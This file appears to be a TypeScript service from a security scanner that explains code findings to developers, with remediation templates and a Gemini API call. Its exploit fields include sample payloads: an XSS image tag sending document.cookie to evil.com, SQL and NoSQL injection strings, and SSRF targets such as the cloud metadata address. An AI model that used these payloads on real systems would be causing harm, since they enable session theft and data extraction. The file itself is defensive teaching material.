import { Injectable, Logger } from '@nestjs/common';
import { ConfigService } from '@nestjs/config';

export interface FindingInput {
  title: string;
  description: string;
  severity: string;
  filePath?: string | null;
  lineNumber?: number | null;
  codeSnippet?: string | null;
}

export interface SeniorDeveloperBreakdown {
  whyItHappened: string;
  howToExploit: string;
  howToFix: string;
  beforeCode: string;
  afterCode: string;
  learningTakeaway: string;
}

export interface AiExplanationResult {
  explanation: string;
  suggestion: string;
  seniorBreakdown: SeniorDeveloperBreakdown;
}

interface HeuristicRuleTemplate {
  keywords: string[];
  breakdown: SeniorDeveloperBreakdown;
}

@Injectable()
export class AiService {
  private readonly logger = new Logger(AiService.name);
  private readonly geminiApiKey: string | undefined;

  private static readonly HEURISTIC_TEMPLATES: HeuristicRuleTemplate[] = [
    {
      keywords: ['aws access key', 'stripe api key', 'google cloud api key', 'slack webhook', 'github personal access token', 'api key', 'secret'],
      breakdown: {
        whyItHappened:
          'A live credential or API secret was written directly inside source code instead of being loaded at runtime from environment variables or a secret manager.',
        howToExploit:
          'Anyone with read access to the repository (or leaked build artifacts/Git history) can copy the credential, authenticate as your backend, steal customer data, or rack up cloud charges.',
        howToFix:
          '1. Rotate/revoke the exposed key immediately in your provider dashboard.\n2. Move it into `.env` (gitignored) or your cloud secret manager and inject via `ConfigService`.\n3. Purge it from git history if the repo was ever public.',
        beforeCode: "const stripeKey = 'sk_live_51Abc...';",
        afterCode: "const stripeKey = this.configService.getOrThrow<string>('STRIPE_SECRET_KEY');",
        learningTakeaway: 'Never hardcode credentials in code; always read secrets from runtime environment configuration.',
      },
    },
    {
      keywords: ['private key', 'exposed sensitive credentials file'],
      breakdown: {
        whyItHappened:
          'A private key or `.env` credentials file was tracked in Git instead of being excluded in `.gitignore`.',
        howToExploit:
          'Attackers scan public and leaked repos specifically for `.env`, `.pem`, and `id_rsa` files to decrypt traffic, forge JWTs, or SSH straight into production servers.',
        howToFix:
          'Revoke and regenerate the key pair immediately, remove the file from Git tracking (`git rm --cached`), and add `.env*`, `*.pem`, and `*.key` to `.gitignore`.',
        beforeCode: 'git add .env private.pem',
        afterCode: '# In .gitignore:\n.env*\n*.pem\n*.key',
        learningTakeaway: 'Keep `.env` and private keys strictly outside version control on every branch.',
      },
    },
    {
      keywords: ['database connection string'],
      breakdown: {
        whyItHappened:
          'The full database URL including username and password was embedded directly inside application source code.',
        howToExploit:
          'An attacker who reads this string gets direct superuser/admin access to connect to your PostgreSQL/MongoDB instance, dump tables, or wipe production data.',
        howToFix:
          'Move `DATABASE_URL` into environment secrets, rotate the database password immediately, and enforce SSL/TLS connections.',
        beforeCode: "const dbUrl = 'postgresql://admin:Pass123@db.host:5432/prod';",
        afterCode: "const dbUrl = process.env.DATABASE_URL; // Loaded from encrypted cloud env",
        learningTakeaway: 'Treat database connection strings with embedded passwords as top-tier production secrets.',
      },
    },
    {
      keywords: ['hardcoded jwt signing secret'],
      breakdown: {
        whyItHappened:
          'A static fallback or literal string was passed as the JWT signing secret in `JwtModule.register` or `jwt.sign()`.',
        howToExploit:
          'Because the secret is visible in source code, an attacker can forge valid JWT tokens for any `userId` and `role: "ADMIN"`, completely bypassing authentication.',
        howToFix:
          'Use `JwtModule.registerAsync` with NestJS `ConfigService` and a high-entropy 256-bit `JWT_SECRET` environment variable with short `expiresIn`.',
        beforeCode: "JwtModule.register({ secret: 'my-secret-key' })",
        afterCode:
          "JwtModule.registerAsync({\n  inject: [ConfigService],\n  useFactory: (cfg: ConfigService) => ({\n    secret: cfg.getOrThrow<string>('JWT_SECRET'),\n    signOptions: { expiresIn: '15m' },\n  }),\n})",
        learningTakeaway: 'Never commit or hardcode a JWT secret—any attacker who knows it can mint Admin tokens at will.',
      },
    },
    {
      keywords: ['browser storage', 'localstorage', 'sessionstorage'],
      breakdown: {
        whyItHappened:
          'Authentication tokens are stored in `localStorage` or `sessionStorage`, which are readable by any JavaScript running on the page.',
        howToExploit:
          'If a single third-party script or XSS bug runs on your React app, one line of attacker JS (`localStorage.getItem("token")`) steals the user’s session permanently.',
        howToFix:
          'Store session/refresh tokens in `HttpOnly`, `Secure`, `SameSite=Lax` (or `Strict`) cookies set by the NestJS backend, and keep short-lived access tokens in React memory only.',
        beforeCode: "localStorage.setItem('accessToken', data.accessToken);",
        afterCode: "// Backend sets HttpOnly cookie; frontend sends `credentials: 'include'`\nfetch('/api/v1/auth/me', { credentials: 'include' });",
        learningTakeaway: 'Browser storage is readable by JavaScript; keep sensitive auth cookies `HttpOnly`.',
      },
    },
    {
      keywords: ['plaintext password'],
      breakdown: {
        whyItHappened:
          'User passwords are being checked using `===` string equality instead of a slow, salted cryptographic password hash.',
        howToExploit:
          'If the database is leaked or read via a backup/SQL bug, every single user password is exposed in readable plaintext, enabling credential-stuffing across all accounts.',
        howToFix:
          'Always hash passwords on registration with `bcrypt` (cost >= 10) or `argon2`, and verify logins with `bcrypt.compare(plain, user.passwordHash)`.',
        beforeCode: 'if (dto.password === user.password) { ... }',
        afterCode: 'const isValid = await bcrypt.compare(dto.password, user.password);',
        learningTakeaway: 'Passwords must never be stored or compared in plaintext—always use salted adaptive hashing.',
      },
    },
    {
      keywords: ['missing @useguards', 'useguards'],
      breakdown: {
        whyItHappened:
          'A NestJS controller or state-changing route (`@Post`, `@Put`, `@Patch`, `@Delete`) was declared without an authentication guard (`@UseGuards(JwtAuthGuard)`).',
        howToExploit:
          'Any unauthenticated visitor on the internet can call this endpoint directly with `curl` or Postman to create, modify, or delete database records.',
        howToFix:
          'Apply `@UseGuards(JwtAuthGuard)` at the controller class level (or on every non-public route) and scope mutations to `@GetUser("id")`.',
        beforeCode: "@Controller('scans')\nexport class ScansController {\n  @Post(':id') trigger() {}\n}",
        afterCode: "@UseGuards(JwtAuthGuard)\n@Controller('scans')\nexport class ScansController {\n  @Post(':id') trigger(@GetUser('id') userId: string) {}\n}",
        learningTakeaway: 'Deny by default: protect every NestJS mutation controller with `@UseGuards(JwtAuthGuard)`.',
      },
    },
    {
      keywords: ['sql injection'],
      breakdown: {
        whyItHappened:
          'User input was concatenated or interpolated directly inside a raw SQL string (`$queryRawUnsafe` or template string in `query(...)`).',
        howToExploit:
          'An attacker can send input like `\' OR 1=1 --` or `UNION SELECT password FROM "User"` to bypass queries, extract the entire database, or drop tables.',
        howToFix:
          'Use Prisma ORM typed methods (`findFirst`, `create`) or tagged template `prisma.$queryRaw` which automatically binds parameters safely.',
        beforeCode: "await this.prisma.$queryRawUnsafe(`SELECT * FROM \"User\" WHERE email = '${email}'`);",
        afterCode: 'await this.prisma.$queryRaw`SELECT * FROM "User" WHERE email = ${email}`;',
        learningTakeaway: 'Never concatenate variables into SQL strings; always use parameterized queries or ORM builders.',
      },
    },
    {
      keywords: ['mass assignment'],
      breakdown: {
        whyItHappened:
          'The raw HTTP request body (`req.body` or unvalidated `body`) was forwarded directly into a Prisma/DB `create` or `update` call.',
        howToExploit:
          'An attacker adds `"role": "ADMIN"` or `"userId": "victim_id"` into the JSON payload during signup/profile update and silently escalates privileges.',
        howToFix:
          'Bind request bodies to strict `class-validator` DTOs with global `ValidationPipe({ whitelist: true, forbidNonWhitelisted: true })` and explicitly pick allowed fields.',
        beforeCode: 'await this.prisma.user.update({ where: { id }, data: req.body });',
        afterCode: 'await this.prisma.user.update({ where: { id }, data: { name: dto.name } });',
        learningTakeaway: 'Explicitly whitelist allowed columns before writing request data to the database.',
      },
    },
    {
      keywords: ['nosql injection'],
      breakdown: {
        whyItHappened:
          'Raw `req.body` or `req.query` objects—or `$where` expressions—are passed straight into database filter queries.',
        howToExploit:
          'Sending JSON like `{"password": {"$ne": null}}` turns a login or lookup filter into an always-true condition, bypassing authentication.',
        howToFix:
          'Validate inputs as explicit strings/primitives via DTOs before passing them into query filters, and disable `$where`.',
        beforeCode: 'await Model.findOne(req.body);',
        afterCode: 'await Model.findOne({ email: String(dto.email) });',
        learningTakeaway: 'Sanitize and type-narrow filter values to primitives before executing DB queries.',
      },
    },
    {
      keywords: ['eval(', 'dynamic code injection'],
      breakdown: {
        whyItHappened:
          'Code uses `eval()` or `new Function()` to interpret strings as executable JavaScript at runtime.',
        howToExploit:
          'If any attacker-controlled value reaches `eval()`, they gain full Remote Code Execution (RCE) on your server and can read `process.env` or run shell commands.',
        howToFix:
          'Replace `eval()` with `JSON.parse()` for data or safe declarative lookup maps/parsers.',
        beforeCode: 'const data = eval("(" + userInput + ")");',
        afterCode: 'const data = JSON.parse(userInput) as Record<string, unknown>;',
        learningTakeaway: 'Never execute untrusted strings as code; use structured data parsers.',
      },
    },
    {
      keywords: ['dangerouslysetinnerhtml', 'cross-site scripting', 'xss'],
      breakdown: {
        whyItHappened:
          'Raw HTML is rendered directly into the React DOM using `dangerouslySetInnerHTML` without prior sanitization.',
        howToExploit:
          'An attacker submits `<img src=x onerror="fetch(\'https://evil.com/?c=\'+document.cookie)">`, executing arbitrary JS in every viewer’s browser.',
        howToFix:
          'Render text via standard JSX (`{text}`), or sanitize HTML strictly with `DOMPurify.sanitize(html)` before rendering.',
        beforeCode: '<div dangerouslySetInnerHTML={{ __html: userBio }} />',
        afterCode: '<div>{userBio}</div> // Or: DOMPurify.sanitize(userBio)',
        learningTakeaway: 'React auto-escapes JSX expressions; avoid `dangerouslySetInnerHTML` unless sanitized with DOMPurify.',
      },
    },
    {
      keywords: ['ssrf', 'server-side request forgery'],
      breakdown: {
        whyItHappened:
          'A URL supplied in `req.query`, `req.body`, or `req.params` is fetched directly by the backend server without hostname/IP validation.',
        howToExploit:
          'An attacker passes `http://169.254.169.254/latest/meta-data/` or `http://127.0.0.1:6379` to make your backend leak cloud IAM credentials or hit internal services.',
        howToFix:
          'Validate outbound URLs through an SSRF guard (`SecurityGuardUtil.validateSafeUrl`) that allows only HTTPS and blocks loopback, private, and link-local IPs.',
        beforeCode: 'const res = await fetch(req.body.webhookUrl);',
        afterCode: 'const safeUrl = SecurityGuardUtil.validateSafeUrl(dto.webhookUrl);\nconst res = await fetch(safeUrl);',
        learningTakeaway: 'Never let users dictate where your server makes HTTP requests without IP/domain allowlisting.',
      },
    },
    {
      keywords: ['cors'],
      breakdown: {
        whyItHappened:
          'CORS is configured with a wildcard (`*` or `origin: true`), permitting any external domain to issue browser requests to your API.',
        howToExploit:
          'A malicious website visited by your logged-in user can make cross-origin API requests and exfiltrate private user data when credentials are included.',
        howToFix:
          'Restrict `origin` to an explicit allowlist of trusted frontend domains loaded from `ALLOWED_ORIGINS`.',
        beforeCode: "app.enableCors({ origin: '*', credentials: true });",
        afterCode: 'app.enableCors({ origin: allowedOrigins, credentials: true });',
        learningTakeaway: 'Always lock down CORS origins to known frontend domains in production.',
      },
    },
    {
      keywords: ['unvalidated @body()', 'validationpipe', 'helmet'],
      breakdown: {
        whyItHappened:
          'The NestJS API accepts untyped `@Body()` payloads or omits global `ValidationPipe` / `helmet()` security middleware.',
        howToExploit:
          'Attackers send unexpected fields, oversized payloads, or exploit missing browser security headers (clickjacking, MIME sniffing).',
        howToFix:
          'Define a DTO class with `class-validator` decorators, enable `ValidationPipe({ whitelist: true, forbidNonWhitelisted: true })`, and register `app.use(helmet())`.',
        beforeCode: "@Post()\ncreate(@Body() body: any) { ... }",
        afterCode: "@Post()\ncreate(@Body() dto: CreateItemDto) { ... }",
        learningTakeaway: 'Validate every DTO strictly at the API boundary and enforce Helmet security headers globally.',
      },
    },
    {
      keywords: ['md5', 'sha1', 'cryptographic failure'],
      breakdown: {
        whyItHappened:
          'Deprecated hashing algorithms (`md5` or `sha1`) are used in application code.',
        howToExploit:
          'MD5 and SHA-1 suffer from practical collision and brute-force attacks, allowing attackers to forge checksums or crack weak tokens.',
        howToFix:
          'Upgrade to `sha256` for data integrity/tokens and `bcrypt` or `argon2` for passwords.',
        beforeCode: "crypto.createHash('md5').update(value).digest('hex');",
        afterCode: "crypto.createHash('sha256').update(value).digest('hex');",
        learningTakeaway: 'Use SHA-256+ for digests and adaptive hashes (bcrypt/argon2) for credentials.',
      },
    },
    {
      keywords: ['vulnerable dependency', 'restrictive license'],
      breakdown: {
        whyItHappened:
          'A third-party npm dependency with a known CVE/supply-chain compromise or copyleft license (`GPL`/`AGPL`) is listed in `package.json`.',
        howToExploit:
          'Malicious or unpatched dependencies run during `npm install` or at runtime with full backend privileges, leaking env vars or introducing RCE.',
        howToFix:
          'Remove compromised packages immediately, run `npm audit fix`, or replace copyleft libraries with MIT/Apache-2.0 alternatives.',
        beforeCode: '"dependencies": { "event-stream": "^3.3.6" }',
        afterCode: '// Upgrade patched package or switch to audited MIT-licensed library',
        learningTakeaway: 'Audit `package.json` dependencies and licenses continuously before production releases.',
      },
    },
  ];

  constructor(private readonly config: ConfigService) {
    this.geminiApiKey = this.config.get<string>('GEMINI_API_KEY');
  }

  /**
   * Generates Senior-Developer-grade explanations and remediation suggestions for a finding.
   */
  async explainFinding(finding: FindingInput): Promise<AiExplanationResult> {
    if (this.geminiApiKey) {
      try {
        const geminiResult = await this.callGeminiApi(finding);
        if (geminiResult) return geminiResult;
      } catch (err: unknown) {
        const message = err instanceof Error ? err.message : String(err);
        this.logger.warn(`Gemini API call failed, falling back to heuristics: ${message}`);
      }
    }

    return this.buildHeuristicResult(finding);
  }

  /**
   * Synchronously builds structured Senior Developer mentorship breakdown (used by Readiness Reports & fallback).
   */
  buildSeniorBreakdownSync(finding: FindingInput): SeniorDeveloperBreakdown {
    const titleLower = finding.title.toLowerCase();

    for (const template of AiService.HEURISTIC_TEMPLATES) {
      if (template.keywords.some((kw) => titleLower.includes(kw))) {
        return template.breakdown;
      }
    }

    return {
      whyItHappened:
        'This code pattern deviates from secure NestJS/Node/React engineering practices and introduces potential attack surface.',
      howToExploit:
        'Depending on runtime inputs and deployment exposure, an attacker may abuse this weakness to bypass checks or access unintended resources.',
      howToFix:
        'Apply defense-in-depth: validate inputs via DTOs, enforce authentication guards and ownership checks, and avoid unsafe APIs.',
      beforeCode: finding.codeSnippet?.trim() || '// Unverified or risky implementation pattern',
      afterCode: '// Validate input, enforce @UseGuards(JwtAuthGuard), and scope data access by userId',
      learningTakeaway: 'Assume all external input is untrusted and verify both authentication and authorization on every layer.',
    };
  }

  /**
   * Formats a SeniorDeveloperBreakdown into backward-compatible `explanation` and `suggestion` strings.
   */
  private formatResultFromBreakdown(breakdown: SeniorDeveloperBreakdown): AiExplanationResult {
    const explanation = [
      `Why it happened: ${breakdown.whyItHappened}`,
      `How an attacker can exploit it: ${breakdown.howToExploit}`,
    ].join('\n\n');

    const suggestion = [
      `How to fix:\n${breakdown.howToFix}`,
      `Before (Vulnerable):\n${breakdown.beforeCode}`,
      `After (Secure):\n${breakdown.afterCode}`,
      `Key Lesson: ${breakdown.learningTakeaway}`,
    ].join('\n\n');

    return {
      explanation,
      suggestion,
      seniorBreakdown: breakdown,
    };
  }

  private buildHeuristicResult(finding: FindingInput): AiExplanationResult {
    const breakdown = this.buildSeniorBreakdownSync(finding);
    return this.formatResultFromBreakdown(breakdown);
  }

  /**
   * Gemini Generative Language API call using Senior Security Mentor JSON schema
   */
  private async callGeminiApi(finding: FindingInput): Promise<AiExplanationResult | null> {
    const model = this.config.get<string>('GEMINI_MODEL') ?? 'gemini-2.0-flash';
    const prompt = `You are a Staff Security Engineer mentoring a developer ("Explain Like a Senior Developer").
Analyze this vulnerability finding from a NestJS / Node.js / React project:
- Title: ${finding.title}
- Severity: ${finding.severity}
- Description: ${finding.description}
- File Path: ${finding.filePath ?? 'N/A'}
- Line: ${finding.lineNumber ?? 'N/A'}
- Code Snippet: ${finding.codeSnippet ?? 'N/A'}

Respond ONLY in valid JSON with these exact 6 string keys:
1. "whyItHappened": Beginner-friendly explanation of the root cause.
2. "howToExploit": Realistic step-by-step scenario of how an attacker exploits this.
3. "howToFix": Clear, actionable steps to fix it.
4. "beforeCode": Concise vulnerable snippet.
5. "afterCode": Secure production-ready replacement snippet.
6. "learningTakeaway": One memorable security rule for the developer.`;

    const res = await fetch(
      `https://generativelanguage.googleapis.com/v1beta/models/${model}:generateContent?key=${this.geminiApiKey}`,
      {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          contents: [{ parts: [{ text: prompt }] }],
          generationConfig: { responseMimeType: 'application/json' },
        }),
      },
    );

    if (!res.ok) return null;

    const json = (await res.json()) as {
      candidates?: Array<{ content?: { parts?: Array<{ text?: string }> } }>;
    };
    const rawText = json.candidates?.[0]?.content?.parts?.[0]?.text;
    if (!rawText) return null;

    const parsed = JSON.parse(rawText) as Partial<SeniorDeveloperBreakdown>;
    const fallback = this.buildSeniorBreakdownSync(finding);

    const breakdown: SeniorDeveloperBreakdown = {
      whyItHappened: parsed.whyItHappened ?? fallback.whyItHappened,
      howToExploit: parsed.howToExploit ?? fallback.howToExploit,
      howToFix: parsed.howToFix ?? fallback.howToFix,
      beforeCode: parsed.beforeCode ?? fallback.beforeCode,
      afterCode: parsed.afterCode ?? fallback.afterCode,
      learningTakeaway: parsed.learningTakeaway ?? fallback.learningTakeaway,
    };

    return this.formatResultFromBreakdown(breakdown);
  }
}
